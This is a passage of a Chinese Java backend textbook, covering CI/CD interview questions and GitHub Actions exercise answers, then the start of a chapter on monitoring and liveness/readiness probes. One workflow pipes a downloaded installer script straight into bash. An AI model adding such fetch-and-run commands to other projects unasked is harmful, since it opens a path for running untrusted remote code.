**Q8. 镜像标签应该怎么打？为什么不用** `latest` **部署？** **参考答案：** 每次构建打一个不可变的提交标签（如 `sha-1a2b3c4` ），正式版本再打语义化版本标签 （ `1.2.0` 、 `1.2` ）。部署总是指定不可变标签，并记录当前部署的是哪个，回滚就是部署上一个标签。 `latest` 是会移动的指针：看不出线上运行的是哪次提交，不同时间拉取的机器版本可能不一致，回滚时旧的 `latest` 已经不存在了。

**考察点：** 可追溯性、不可变制品、回滚能力。

### 实践 Practical

**Q9. 本地测试都通过，CI 却失败了，你怎么排查？** **参考答案：** 先看失败的是哪个 step、最底层的报错是什么，再对照环境差异逐项排除：时区（CI 是 UTC， 可以用 `-Duser.timezone=UTC` 在本地重现）、文件名大小写（Linux 区分）、测试执行顺序（用 - `Dsurefire.runOrder=reversealphabetical` 重现共享状态问题）、本机才有的环境变量、本地仓库里手工安装 的 JAR、残留的 `target/` 文件（本地执行 `mvn clean verify` ）、换行符与可执行权限。我遇到过订单号测试 本地通过、CI 失败，期望值差了 8 小时，根因是代码用了系统默认时区，修复是统一用 UTC 并注入 `Clock` 。

Java 后端开发完整自学教材 · 第四卷 第 53 章 CI/CD 与 GitHub Actions

**考察点：** 是否有系统的排查方法，能否在本地重现 CI 环境，有没有真实的案例。

**Q10. CI 要跑 20 分钟，怎样优化？**

**参考答案：** 先看每个 job、每个 step 的耗时，找到瓶颈再动手。常见手段：依赖缓存（ `cache: maven` ）与镜

像层缓存（ `type=gha` ）；互不依赖的检查拆成并行的 job；便宜的检查放前面；用 `concurrency` 取消过时的 运行；慢的端到端测试移到合并后或夜间；少用完整的 Spring 上下文、多用切片测试；必要时换更大的 runner。不能做的是为了快而跳过测试。

**考察点：** 用数据定位瓶颈的习惯，以及缓存、并行、分层测试等手段的掌握程度。

**Q11. 上线后发现问题，怎样回滚？流水线怎样支持回滚？**

**参考答案：** 回滚的前提是制品不可变且可追溯。我们的镜像按提交 SHA 打标签，部署脚本每次成功都记录当 前标签，健康检查失败时自动回滚到上一个标签；人工回滚就是在部署工作流中填入上一个版本的标签再执行 一次，几十秒完成。数据库迁移要向后兼容（先加列、后删列），否则回滚应用也恢复不了。对应的代码修复 通过 `git revert` 走正常的 PR 流程。

**考察点：** 是否理解“回滚等于部署旧的不可变制品”，以及数据库变更对回滚的影响。

### 场景 Scenario

**Q12. 有同事直接推送到 main，把一个没通过测试的修改带上了生产。你会从流程上做哪些改进？**

**参考答案：** 不追究个人，而是让同样的事情无法再发生：为 main 开启分支保护，禁止直接推送与强制推

送，必须通过 PR；把构建与集成测试设为必需检查并要求分支与 main 同步；至少一人批准；镜像只从 main 上通过全部检查的提交构建；生产部署通过 Environment 审批，部署分支只允许 main；补上本次漏掉 的测试，并在复盘中检查管理员的绕过权限是否需要收紧。

**考察点：** 能否用制度和自动化解决问题，而不是依赖“大家注意一点”。

**Q13. Dependabot 提了一个 Spring Boot 补丁版本升级的 PR，CI 是绿的，可以直接合并吗？如果是从**

**3.5 升级到 4.0 呢？**

**参考答案：** 补丁版本通常只修复缺陷和漏洞，CI 通过、看过 Release Notes 没有破坏性变更，一般可以合 并，合并后照常经过 staging 验证。主版本升级是另一回事：Boot 4 改了大量 API、配置项和依赖版本（附 录 D），CI 绿色只说明测试覆盖到的部分没有问题，需要专门的迁移计划、完整回归和灰度上线，所以我们 在 `dependabot.yml` 中忽略了主版本升级。CI 的绿灯是必要条件，不是充分条件。

**考察点：** 对语义化版本风险的判断，对自动化测试边界的认识。

**Q14. 开源项目的外部贡献者提交了 PR，你们有一个需要密钥的端到端测试，怎样设计流水线？**

**参考答案：** fork 的 PR 拿不到 Secrets，这是 GitHub 有意的安全设计，不能绕过。PR 阶段只运行不需要密 钥的构建、单元与集成测试，需要密钥的测试用条件判断只在 push 事件或本仓库分支的 PR 上运行；维护者 评审代码确认安全后，再把修改合入或推到本仓库的分支上触发完整测试。绝不能为此改用 `pull_request_target` 并 checkout、运行 PR 的代码，那等于让陌生人用你的密钥执行任意代码。 **考察点：** 对 fork PR、 `pull_request_target` 风险的理解，以及兼顾安全与协作的设计能力。

Java 后端开发完整自学教材 · 第四卷 第 53 章 CI/CD 与 GitHub Actions

### 53.16 本章小结

CI/CD 把“写完代码之后的事情”从依赖人的记忆与自觉，变成了每次提交都会自动、可重复执行的流程。 本章的主线可以归纳为四句话：

- **提交即测试**：工作流在全新的 runner 上执行与本地完全相同的 `mvn -B verify` ，规范检查、单元与切片 测试、覆盖率与静态分析按“便宜的在前”排列，任何一项失败流水线就停止；集成测试用 `services` 或 Testcontainers 获得真实的 MySQL。
- **合并即构建镜像**：只有合并到 main 或推送版本标签、且测试全部通过的提交才产出镜像，镜像按提交 SHA 与语义化版本打不可变的标签，推送到 GHCR， `GITHUB_TOKEN` 只在这个 job 中拥有 `packages:` `write` 。
- **一键部署**：服务器上的 `deploy.sh` 负责拉取、重建、健康检查与自动回滚，工作流只负责安全地触发它；

Secrets 按环境隔离、经 `env` 传入，生产部署由 Environment 的审批人放行。

- **规则由平台执行**：分支保护与必需检查让红色的 PR 无法合并，actionlint 在提交前发现工作流本身的错 误，Dependabot 持续推送依赖更新。

工具会更换，阶段划分、失败即停止、最小权限、不可变制品、可回滚的部署这些原则不会变。遇到 CI 故 障，先找到失败的 step 和最底层的报错，再对照环境差异清单在本地重现。

**知识连接** **本章知识的后续应用**

- **第 54 章**：部署脚本只检查了 `/actuator/health` ，上线后的指标、日志与告警由监控体系负责，持 续部署离不开它。
- **第 55 章**：Checkstyle、SpotBugs 只能检查机器能判断的规则，命名、职责划分与重构仍需要 Code Review 中的人来把关。
- **第 61 章**：线上故障定位时先对照“那个时间点发布了什么”（61.5.3 节），本章按提交号打的镜像 标签与部署记录就是答案；61.4.24 节的“差 8 小时”与 53.6.6 节的时区问题同源。
- **第 62–65 章**：LearnHub 综合项目的 `.github/workflows/ci.yml` 使用同样的结构：build、 Testcontainers 集成测试、GHCR 镜像。
- **第 66 章**：一个带有可运行 CI、分支保护与清晰提交历史的 GitHub 仓库，是比简历上的“熟悉 CI/CD”更有说服力的证明。

### 53.17 掌握检查清单（Mastery Checklist）

我能用一个具体团队的例子，说清持续集成、持续交付、持续部署的区别。

我能不看资料写出“push 与 PR 时执行 `mvn -B verify` ”的工作流，并逐行解释每个关键字。

我能解释 job 之间为什么不共享文件，并选择 Artifact 或缓存解决对应的问题。

我能用 `services` 为 job 提供 MySQL，配置健康检查，并说出 job 在 runner 上与在容器中时主机名的

区别。

我能写出构建并推送 GHCR 镜像的 job，正确配置 `permissions` ，并说出每个镜像标签从何而来。

我能编写手动触发的部署工作流和带健康检查、自动回滚的部署脚本，Secrets 全部经 `env` 传入。

我能为 main 配置分支保护与必需检查，并解释路径过滤和下游 job 为什么不适合作为必需检查。

Java 后端开发完整自学教材 · 第四卷 第 53 章 CI/CD 与 GitHub Actions

我能在 Maven 中配置 JaCoCo、Checkstyle、SpotBugs 门禁，读懂它们失败时的输出并修复问题。 我能用 actionlint 检查工作流，看懂它报出的触发条件、action 输入、表达式和权限错误。 遇到“本地通过、CI 失败”时，我能按环境差异清单在本地重现并定位根因。

我能识别脚本注入、 `pull_request_target` 误用、过大的令牌权限等 CI 安全问题，并给出正确写法。

### 53.18 练习答案与解析

**练习 53-1 解答**　(1) 只做到了持续集成：测试自动化了，发布仍是手工的。(2) 持续交付：镜像自动产出并 自动部署到 staging，生产发布由人决定、一键完成。(3) 持续部署：通过流水线的提交自动上线，中间没有 人工审批。判断的关键是“自动化到哪一步”和“上线是否需要人”。

**练习 53-2 解答**　便宜、快速、最容易失败的检查放在前面，失败时最快得到反馈、最少浪费资源： Checkstyle 只读源码，几秒钟就能完成；镜像构建最慢。更重要的是，制品只能来自通过全部检查的提交。 如果先构建并推送镜像再测试，测试失败的提交也会在仓库中留下一个可以部署的镜像，迟早有人把它部署上 线；同时每次失败都白白花掉构建镜像的时间。

**练习 53-3 解答**　每个 job 运行在一台全新的 runner 上，job 结束机器就被销毁， `build` job 中的 `target/` 不会出现在 `docker` job 里。解决办法：(1) `build` job 用 `actions/upload-artifact` 上传 JAR， `docker` job 用 `actions/download-artifact` 下载；(2) 像本章一样在 Dockerfile 的构建阶段重新执行 `mvn package` ，镜 像只依赖源代码；(3) 把打包与构建镜像放在同一个 job 的连续 step 中。注意缓存不适合做这件事，它是用 来加速的，可能被淘汰。

**练习 53-4 解答**　一旦声明了 `permissions` ，没有列出的权限全部是 `none` ；job 级别的 `permissions` 还会 替换顶层的配置。于是这个 job 的 `contents` 是 `none` ，checkout 没有读取私有仓库内容的权限。正确写法 是同时声明 `contents: read` 与 `packages: write` 。

**练习 53-5 解答**　`secrets` 是加密保存的敏感值，日志中自动打码，只能覆盖更新、不能再次查看，例如 `DEPLOY_SSH_KEY` ； `vars` 是在仓库、环境或组织设置中保存的非敏感配置，明文可见，例如 `APP_URL` ； `env` 是在工作流文件中定义、作为进程环境变量传给命令的值，可以引用前两者，例如集成测试 job 中的 `SPRING_DATASOURCE_URL` （它指向一次性的测试容器，所以可以明文写在文件里）。

**练习 53-6 解答**　(a) 不触发： `push` 只匹配 `main` 与 `release/**` 。(b) 触发： `pull_request.branches` 过滤 的是目标分支，目标是 main。(c) 不触发： `push` 只定义了 `branches` 而没有定义 `tags` ，官方文档规定这时 推送标签不会触发。(d) 不触发：同时定义了 `branches` 与 `paths-ignore` 时两个条件都要满足，这次修改的 文件全部被忽略。(e) 不触发：提交信息中的 `[skip ci]` 会跳过由 push 与 pull\_request 触发的工作流。 **练习 53-7 解答**　(1) `sha-4f2c9e1` 、 `latest` ： `type=sha` 取 7 位短提交号；不是标签事件，两条 `type=semver` 都不生效；main 是默认分支，生成 `latest` 。(2) `sha-8d3b7a0` 、 `2.1.0` 、 `2` ： `{{version}}` 去 掉前缀 `v` ， `{{major}}` 只保留主版本号；标签事件不属于默认分支， `latest` 不生成； `flavor:` `latest=false` 也关闭了 metadata-action 在版本标签上自动添加 `latest` 的默认行为。 **练习 53-8 解答**　(1) `integration-test` 依赖 `build` ，被跳过； `docker` 依赖前两者，同样被跳过（而且 PR 上它的 `if` 本来就为假）。(2) 这个检查起不到任何保护作用：PR 上 `docker` 总是因为 `if` 为假而跳过，按 官方文档的规则，因条件跳过的 job 报告为 Success； `build` 失败导致它被跳过时，也可能不会阻止合并。 必需检查应该选择真正执行测试的 `Build and test` 与 `Integration tests (MySQL)` 。

Java 后端开发完整自学教材 · 第四卷 第 53 章 CI/CD 与 GitHub Actions

**练习 53-9 解答**　第一次：没有任何缓存，未命中，下载全部依赖，结束时以当前 pom.xml 的哈希为键保存 缓存。第二次：只改了 Java 源码， pom.xml 的哈希不变，精确命中，结束时不再保存。第三次： pom.xml 变 了，键随之改变；setup-java 不做前缀模糊匹配，所以未命中，重新下载全部依赖，结束时保存新键的缓 存。另外，其他分支第一次运行时可以读取 main 分支的缓存。

### 练习 53-10 解答　完整工作流如下，笔者用 actionlint 1.7.12 检查无错误：

**YAML**

name: CI

on: push:

 branches: \[main\] pull\_request:

 branches: \[main\]

permissions: contents: read

concurrency: group: ${{ github.workflow }}-${{ github.ref }}

 cancel-in-progress: true

jobs: build:

 runs-on: ubuntu-latest timeout-minutes: 20

 steps: - uses: actions/checkout@v4

 - uses: actions/setup-java@v4 with:

 distribution: temurin java-version: '21'

 cache: maven

 - name: Build and test run: mvn -B verify

 - name: Upload test reports if: always()

 uses: actions/upload-artifact@v4 with:

 name: surefire-reports path: target/surefire-reports/

 retention-days: 7

### concurrency.group 用工作流名加 github.ref 组成：同一个 PR 的运行共享 refs/pull/编号/merge ，新提 交取消旧运行；不同分支互不影响。 if: always() 保证测试失败时仍然上传报告。 练习 53-11 解答　即配套工程的 examples/workflows/04-matrix-jdk.yml ，关键部分：

**YAML**

 build: 

| name: Build on JDK ${{ | matrix.java }} |  |
| --- | --- | --- |
| runs-on: ubuntu-latest |  |  |
| continue-on-error: ${{ | matrix.experimental | }} |

 strategy:

Java 后端开发完整自学教材 · 第四卷 第 53 章 CI/CD 与 GitHub Actions

 fail-fast: false matrix:

 java: \['21'\] experimental: \[false\]

 include: - java: '25'

 experimental: true steps:

 _# checkout 与 mvn -B verify 同前，setup-java 中改为 java-version: ${{ matrix.java }}_

matrix 为每个组合生成一个 job， include 追加了 JDK 25 这个组合并给它标上 experimental: true ； continue-on-error 为真时，这个 job 失败不会让整次运行失败，也不会触发 fail-fast 去取消矩阵中的其他 job； fail-fast: false 则保证 JDK 21 失败时 JDK 25 的 job 仍然跑完，照样拿到这份预警信息。分支保护 中只把 Build on JDK 21 设为必需检查。

### 练习 53-12 解答　即 examples/workflows/06-release-jar.yml ，关键部分：

**YAML**

on: push:

 tags: \['v\*.\*.\*'\]

jobs: release:

 runs-on: ubuntu-latest permissions:

 contents: write _# 创建 Release 需要写仓库内容的权限_ steps:

 _# checkout、setup-java 与 mvn -B verify 同前_ - name: Create GitHub Release

 env: GH\_TOKEN: ${{ github.token }}

 run: gh release create "$GITHUB\_REF\_NAME" target/minimall.jar --generate-notes

托管 runner 预装了 GitHub CLI，它从 GH\_TOKEN 读取令牌； GITHUB\_REF\_NAME 在标签事件中就是标签名 v1.2.0 ； --generate-notes 根据两次发布之间合并的 PR 自动生成说明。注意：由 GITHUB\_TOKEN 创建的 Release 不会再触发其他监听 release 事件的工作流，这是 GitHub 防止工作流无限递归的规则。 **练习 53-13 解答**　四个错误：(1) needs: biuld 拼错，应为 build ，否则 job 依赖一个不存在的 job，工作 流无法运行；(2) 权限名 package 应为 packages ；(3) step 的 if 中不能使用 secrets 上下文，确实需要 按 Secret 是否存在来决定时，先在 job 的 env 中映射，再判断 env ： env: GHCR\_TOKEN: ${{ secrets.GHCR\_TOKEN }} ， if: env.GHCR\_TOKEN != '' ，本例用的是 GITHUB\_TOKEN ，直接删掉这个 if 即 可；(4) step 的 ID 是 meta ，引用要写 steps.meta.outputs.tags 。另外建议与最终版 ci.yml 保持一致， 补上 docker/setup-buildx-action （ type=gha 缓存等功能需要它创建的构建器）与 context: . （不写时 build-push-action 默认直接从 Git 仓库拉取源码构建，checkout 之后对文件的修改都不会生效），修复 后：

**YAML**

 needs: build permissions:

 contents: read packages: write

 steps: - uses: actions/checkout@v4

Java 后端开发完整自学教材 · 第四卷 第 53 章 CI/CD 与 GitHub Actions - uses: docker/setup-buildx-action@v3

 - uses: docker/login-action@v3 with:

 registry: ghcr.io username: ${{ github.actor }}

 password: ${{ secrets.GITHUB\_TOKEN }} _# metadata-action 同上_

 - uses: docker/build-push-action@v6 with:

 context: . push: true

 tags: ${{ steps.meta.outputs.tags }}

**练习 53-14 解答**　**原因**： OrderListTest 隐含假设 OrderCreateTest 先运行并往共享的静态列表中加了数 据。surefire 在同一个 JVM 中按“文件系统顺序”执行测试类：Windows 上大致是字母顺序， OrderCreateTest 恰好排在前面；Linux 上的遍历顺序不同，一旦 OrderListTest 先运行，列表是空的，测 试失败。**本地重现**： -Dsurefire.runOrder=reversealphabetical （或 random ）。**修复**：每个测试自己准备数 据、不依赖其他测试，例如 OrderListTest 在 @BeforeEach 中清空并写入它需要的数据， OrderCreateTest 同样先清空：

**Java**

@BeforeEach void resetStore() {

 FakeOrderStore.ORDERS.clear(); FakeOrderStore.ORDERS.add("20260315083000123000001");

}

更好的做法是去掉静态共享状态，每个测试创建自己的 FakeOrderStore 实例，这正是第 48 章 FIRST 原则中 的 Independent。

**练习 53-15 解答**　Windows 的文件系统不区分大小写， Products-IT.sql 能找到 products-it.sql ；CI 的 Linux 区分大小写，这两个名字是两个不同的文件，于是报“不存在”。**修复**：注解与文件名完全一致，写成 @Sql("/sql/products-it.sql") 。**预防**：资源文件名统一使用小写加连字符；推送前在本地执行 mvn clean verify 。笔者第一次没有 clean 时测试仍然通过，是因为 target/test-classes/sql/ 中还留着上一次构建 复制过去的 products-it.sql ：本地的 target/ 会残留旧文件，而 CI 每次都从干净的目录开始，这本身就是 “本地通过、CI 失败”的又一个原因。

**练习 53-16 解答**　GitHub 在未指定 shell 时用 bash -e {0} 执行脚本，只有 -e 没有 pipefail 。管道的 退出码取最后一个命令，也就是 tee 的退出码 0，Maven 的失败被吞掉了，step 显示成功。笔者用同样的 方式运行，加上 pipefail 后退出码变为 1。修复是显式指定 Shell：

**YAML**

 - name: Build and test shell: bash _# bash --noprofile --norc -eo pipefail {0}_

 run: mvn -B verify \| tee build.log

也可以在工作流顶层用 defaults: run: shell: bash 统一设置。更简单的做法是不要用管道保存日志：需要 文件时，让 upload-artifact 上传 Maven 生成的报告即可。

**练习 53-17 解答**　参考做法与应观察到的现象：(1) 推送后 Actions 页面出现 CI 的运行，PR 上没有运行 docker job，推送到 main 后才出现镜像； reports Artifact 解压后打开 site/jacoco/index.html 。(2) 检 查名称只有在工作流至少运行过一次后才能在保护规则中搜索到；个人仓库只有自己一个人时，自己不能批准

Java 后端开发完整自学教材 · 第四卷 第 53 章 CI/CD 与 GitHub Actions

### 自己的 PR，可以邀请同学作为协作者，或者在练习时把必需批准数设为 0、只保留必需检查。(3) 测试失败的 PR，合并区域显示检查未通过、合并按钮不可用，Details 链接直接定位到失败的测试；修复并推送后检查重 新运行，通过后才能合并。

|  | **练习 53-18 解答** |  | 　参考工作流（笔者用 actionlint 检查无错误）： |
| --- | --- | --- | --- |
|  |  |  | **YAML** |
| name: | Lint | workflows |  |

on: pull\_request:

 paths: - '.github/workflows/\*\*'

permissions: contents: read

jobs: actionlint:

 runs-on: ubuntu-latest steps:

 - uses: actions/checkout@v4

 - name: Download actionlint 1.7.12 id: get\_actionlint

 shell: bash env:

 BASE: https://raw.githubusercontent.com/rhysd/actionlint run: \|

 bash \<(curl -fsSL "$BASE/v1.7.12/scripts/download-actionlint.bash") 1.7.12

 - name: Check workflow files shell: bash

 run: ${{ steps.get\_actionlint.outputs.executable }} -color

下载脚本是 actionlint 官方推荐的安装方式，它把可执行文件的路径写入 executable 输出，下一步直接使 用；脚本地址固定到 v1.7.12 这个标签、并指定版本参数，而不是每次执行 main 分支上的最新脚本，与 “固定第三方依赖的版本”是同一个道理。这个工作流用了 paths 过滤，所以**不适合**直接设为必需检查：没 有修改工作流的 PR 中它根本不会运行，必需检查会一直处于等待状态（53.9.4 节）。如果要把它设为必需检 查，应去掉 paths ，让它对每个 PR 都运行（actionlint 只需几秒钟）。

Java 后端开发完整自学教材 · 第四卷 第 54 章 监控与可观测性

**PHASE 8 · DEVOPS & DEPLOYMENT · 运维与部署**

## 第 54 章

# 监控与可观测性：Actuator、Metrics 与日志

_Chapter 54 · Monitoring & Observability_

**本章学习目标**

- 解释可观测性三支柱（日志、指标、链路追踪）各自回答什么问题，并能为一个线上问题选出合适的 手段。
- 区分存活检查与就绪检查，说明负载均衡和 Kubernetes 怎样使用它们，并为 MiniMall 设计健康 组。
- 用 Spring Boot Actuator 暴露、保护和隔离管理端点（exposure、access、Spring Security、独 立管理端口），说出 env、heapdump 等敏感端点的风险。
- 编写自定义 `HealthIndicator` ，用 Micrometer 的 Counter、Timer、Gauge、 DistributionSummary 与 `@Timed` 记录业务指标，并避免标签基数爆炸。
- 读懂 `/actuator/prometheus` 的输出，编写 Prometheus 抓取配置、告警规则和常用 PromQL

（ `rate` 、 `increase` 、 `histogram_quantile` ），用 Grafana 搭建看板。

- 说出“黄金信号”，并在 HTTP、JVM、连接池、系统指标中找到对应的度量。
- 用 `/actuator/loggers` 在运行时调整日志级别，用 traceId 串联日志，说明分布式追踪的基本概 念。
- 按“告警 → 指标 → 止血 → 日志与链路 → 根因 → 修复 → 复盘”的流程排查一次线上故障。

**知识连接** **本章在路线图中的位置**

- **前置知识**：第 15 章（JVM 内存、GC 与 MXBean）；第 16 章（线程状态与线程转储）；第 23、 39 章（行锁与事务）；第 24 章（连接池）；第 30 章（自动配置与外部化配置）；第 35 章（统一 异常处理）；第 36 章（日志、MDC 与 traceId）；第 40 章（多条 `SecurityFilterChain` ）；第 51、52 章（容器健康检查、部署与反向代理）。
- **本章解决的问题**：系统上线以后，怎样第一时间知道“它不正常了”，怎样判断影响范围、找到根因 并尽快恢复服务。
- **后续应用**：第 57 章为外部 API 调用设置超时并监控；第 58 章在微服务之间传播链路；第 59 章用 指标定位慢接口；第 61 章的故障排查手册；第 65 章为 LearnHub 配置监控并上线。

Java 后端开发完整自学教材 · 第四卷 第 54 章 监控与可观测性

### 54.1 上线之后：你怎么知道系统是否正常 MUST KNOW

### 54.1.1 一个没有监控的夜晚

周五 21:00，MiniMall 发布了新版本。22:30，客服在群里说“很多用户反馈下不了单”。值班同学登录三台 服务器，分别 `grep` 日志，猜测是数据库的问题，又去看数据库……两个小时后才发现是新版本在事务里调用 了一个很慢的短信接口。这期间有多少订单失败、影响了多少用户，没有人说得清。

同样的故障，换一个有监控的团队：21:06 告警响起——“下单接口 5xx 错误率超过 1%，已持续 5 分 钟”；看板显示问题从 21:00 开始，只有 `POST /api/orders` 出错，同时数据库连接池的等待线程数暴涨；按 错误码筛日志，看到大量 `Connection is not available` ；21:12 回滚，曲线恢复正常。从出问题到恢复只用 了十几分钟。

两个团队的差别不在于谁更会写代码，而在于两个指标：**平均发现时间（Mean Time To Detect，MTTD）**

和 **平均恢复时间（Mean Time To Recovery，MTTR）**。本章的全部内容，都是为了缩短这两个时间。

54.12 节会用真实运行的数据完整复现这次故障。

### 54.1.2 监控与可观测性

**监控（Monitoring）** 是持续收集预先定义好的数据，与阈值比较并在异常时告警，例如“错误率超过 1% 就通知值班”。它擅长发现**已知的**故障模式。

**可观测性（Observability）** 是系统的一种性质：只通过它对外输出的数据（指标、日志、链路），就能推断

出内部发生了什么，甚至回答事先没有想到的问题，而不需要为此临时改代码、重新发布。例如“为什么只有 使用某个优惠券的订单变慢了”，这种问题没人能提前写好告警，但一个可观测的系统能让你在几分钟内查出 答案。

两者不是对立的：可观测性是能力，监控是利用这种能力的日常工作。

**通俗理解** **体检报告、病历和造影**

医生判断一个人是否健康，会看三类信息：体温、血压、心率这些**数字**，随时可测，一眼能看出正常与 否；**病历**详细记录了每次发生了什么；**造影检查**让医生看到血液在血管里流动到哪一段受阻。 回到技术上：指标就是那些数字，日志就是病历，链路追踪就是造影。只有数字，知道“病了”却不知 道原因；只有病历，要从成堆的记录里猜哪里出了问题；三者配合，才能又快又准。

### 54.1.3 三支柱：指标、日志、链路追踪

| **支柱** | **回答的问题** | **数据形态** | **成本特点** | **本书使用的工具** |
| --- | --- | --- | --- | --- |
| 指标 Metrics | 有没有问题？多严重？趋势？ | 带标签的数值时间序列 | 低，基本与请求量无关 | Micrometer + Prometheus +Grafana |
| 日志 Logs | 具体发生了什么？ | 带时间戳的事件（文本或JSON） | 高，与请求量成正比 | Logback + ELK 或 Loki |
| 链路追踪Traces | 慢在哪一段？经过了哪些服务？ | 由 span 组成的调用树 | 中，通常只采样一部分 | Micrometer Tracing + Zipkin等 |

Java 后端开发完整自学教材 · 第四卷 第 54 章 监控与可观测性

- **指标（Metrics）** 是聚合后的数值，例如“过去一分钟 `POST /api/orders` 被调用了 1,200 次，其中 3 次 返回 500，P99 耗时 180 毫秒”。它不记录单个请求，所以很便宜，可以保存几个月、几乎实时地画图 和告警。
- **日志（Logs）** 记录单个事件的细节：哪个订单号、哪个用户、抛了什么异常。第 36 章已经系统学过，它 是定位根因的主要证据，但量大、贵，不适合用来“数数”。
- **链路追踪（Traces）** 记录一个请求从进入系统到返回的完整路径，以及每一段（调用数据库、调用下游服 务、发送消息）各花了多少时间。单体应用中用处有限，到了微服务（第 58 章）几乎不可或缺。

### 54.1.4 三者如何配合

日志 按错误码、traceId

看具体事件 看板

告警 哪个接口、哪台实例 定位根因

指标越过阈值 从何时开始

链路追踪 找到慢的那一段

指标负责“发现与圈定范围”，日志和链路负责“解释原因”。三者之间的纽带是**时间**和 **traceId**：看板告诉 你问题从 21:00 开始、集中在下单接口，你就只查这一段时间、这一个接口的日志；日志里的 traceId 又能 把一次请求的所有日志、乃至它在各个服务中的链路串起来（54.8 节）。

**开发者思维** **为什么不能只靠日志？** 很多团队的“监控”就是出事后 `grep` 日志，这有三个问题。第一，**发现得晚**：日志不会主动通知你， 往往要等用户投诉。第二，**统计成本高**：想知道“过去一小时有多少次库存不足”，要扫描几个 GB 的 日志，而一个计数器只占几十字节。第三，**日志会丢、会被采样**：为了控制成本，生产环境通常只保留 INFO 以上、甚至对成功请求采样，靠它算出的数字并不可靠。

反过来，只有指标也不够：指标告诉你“下单失败率 5%”，却说不出是哪几个订单、为什么失败。所 以第 36 章 36.2 节说“如果需要统计库存不足的次数，应该用指标而不是数日志”，而定位单次失败时 仍然要靠日志。

### 54.2 健康检查：存活与就绪 MUST KNOW

### 54.2.1 健康检查是什么，谁在调用它

**健康检查（Health Check）** 是应用对外提供的一个“自我诊断”接口，通常是一个 HTTP 地址，返回 200 表示健康、503 表示不健康。它是给机器看的，调用者包括：

- **负载均衡器（Load Balancer）**：云厂商的负载均衡会定期请求每个实例的健康检查地址，不健康的实例 不再分配流量。开源版 Nginx 只做“被动”检查（转发失败若干次后暂时跳过这台上游，第 52 章）。

Java 后端开发完整自学教材 · 第四卷 第 54 章 监控与可观测性

- **容器编排系统**：Kubernetes 的 kubelet 定期探测每个容器；Docker Compose 的 `healthcheck` 决定依 赖它的服务何时启动（第 51 章）。
- **部署脚本**：第 50 章的部署脚本启动新版本后，要轮询健康检查，确认启动成功才算发布完成，否则自动 回滚。
- **监控系统**：把健康状态当作一个指标持续记录，异常时告警。

没有健康检查，负载均衡器就会把请求发给一个还在启动、或者已经卡死的实例，用户看到的就是一片超时和

502。

### 54.2.2 存活（liveness）与就绪（readiness）

“健康”其实包含两个不同的问题，混为一谈会出大事故。

**通俗理解** **厨师在不在岗，餐馆能不能接客**

**存活**问的是“厨师还在岗吗”：厨师晕倒了，只能换人（重启）。**就绪**问的是“现在能接客吗”：早上 食材还没送到、中午正在打扫，暂时不接客就行，用不着把厨师换掉。

回到技术上：存活检查失败，编排系统会**重启**实例；就绪检查失败，负载均衡器只是**暂时不转发流量**，

实例继续运行，恢复后自动重新接客。

| **对比项** | **存活 Liveness** | **就绪 Readiness** |
| --- | --- | --- |
| 回答的问题 | 进程是否还能正常工作，要不要重启 | 现在能不能接收流量 |
| 失败的后果 | 重启容器 | 从转发列表中摘除，不重启 |
| 应该反映 | 应用内部是否处于不可恢复的状态 | 启动是否完成、必需依赖是否可用、是否正在停机 |
| 不应该包含 | 数据库、Redis 等外部依赖 | 可以降级运行的非核心依赖 |
| Spring Boot 地址 | `/actuator/health/liveness` | `/actuator/health/readiness` |

Kubernetes 还有第三种 **启动探针（Startup Probe）**：给启动慢的应用一段宽限期，在它成功之前不执行存 活检查，避免应用还没启动完就被判定“死了”而反复重启。

Spring Boot 用 `ApplicationAvailability` 维护这两种状态：**存活状态** `LivenessState` 取值 `CORRECT` /

`BROKEN` ，**就绪状态** `ReadinessState` 取值 `ACCEPTING_TRAFFIC` / `REFUSING_TRAFFIC` 。应用上下文刷新完成后 存活状态变为 `CORRECT` ；所有 `ApplicationRunner` 和 `CommandLineRunner` 执行完毕后，就绪状态才变为 `ACCEPTING_TRAFFIC` ；收到停机信号、开始优雅停机时（第 52 章的 `server.shutdown=graceful` ），就绪状态 变为 `REFUSING_TRAFFIC` ，业务端口随即停止接受新连接，就绪检查不再成功，负载均衡器据此摘除实例，在 途请求处理完再退出。

**常见错误** **在存活检查中检查数据库**

**错误写法**：觉得“数据库连不上，应用也就没用了”，于是把数据库加进存活检查。

**后果**：数据库一次短暂抖动，所有实例的存活检查同时失败，编排系统把它们**全部重启**。重启解决不了 数据库的问题，反而让所有实例同时重新建立连接池、预热缓存，给刚恢复的数据库再压上一座山，这 叫**重启风暴**。

Java 后端开发完整自学教材 · 第四卷 第 54 章 监控与可观测性

**正确写法**：存活检查只反映应用自身的状态（Spring Boot 默认的 `livenessState` ）；外部依赖是否可 用，交给就绪检查或者干脆只做监控告警，54.4.5 节给出 MiniMall 的配置。

### 54.2.3 负载均衡与编排系统怎样使用健康检查

下图是一个实例在 Kubernetes 中从启动、接客到滚动发布被替换的过程：

kubelet MiniMall 实例 Service 负载均衡

启动容器

| GET /livez | 不向该实例转发开始转发用户请求 |
| --- | --- |
| 200 UPGET /readyz | 不向该实例转发开始转发用户请求 |
| 503 启动尚未完成GET /readyz | 不向该实例转发开始转发用户请求 |
| 200 UP滚动发布，发送 SIGTERM | 不向该实例转发开始转发用户请求 |
| 200 UP滚动发布，发送 SIGTERM |  |

readyz 失败（503 或拒绝连接）

摘除实例，在途请求处理完后退出

对应的 Kubernetes 配置大致如下（示例，Kubernetes 的完整用法超出本书范围，见第 51 章 51.16 节的简 介）：

`deployment.yaml`**（节选，示例）** **YAML**

```
livenessProbe:  httpGet:
```

| `path:` `/livez` |  |  | ` # 54.4.5  ` |  | _节：探针在业务端口上的额外地址_ |
| --- | ---: | --- | ---: | --- | --- |
| `port:` `8080` |  |  |  |  |  |
| `periodSeconds:` | `10` |  |  |  |  |
| `failureThreshold:` | `3` | _#_  | _连续_ | `  3  ` | _次失败才重启_ |

```
readinessProbe:  httpGet:
    path: /readyz
```

Java 后端开发完整自学教材 · 第四卷 第 54 章 监控与可观测性

 port: 8080 periodSeconds: 5

 failureThreshold: 3 startupProbe:

 httpGet: path: /livez

 port: 8080 periodSeconds: 5

 failureThreshold: 30 _# 最多给 150 秒启动时间_

### 在 Kubernetes 中运行时（Spring Boot 通过环境变量 KUBERNETES\_SERVICE\_HOST 等识别），Spring Boot

### 3.5 会自动开启这两个探针分组；其他环境需要设置 management.endpoint.health.probes.enabled=true ，

### 54.4.5 节演示。

### 54.3 Spring Boot Actuator：端点、暴露与安全 MUST KNOW

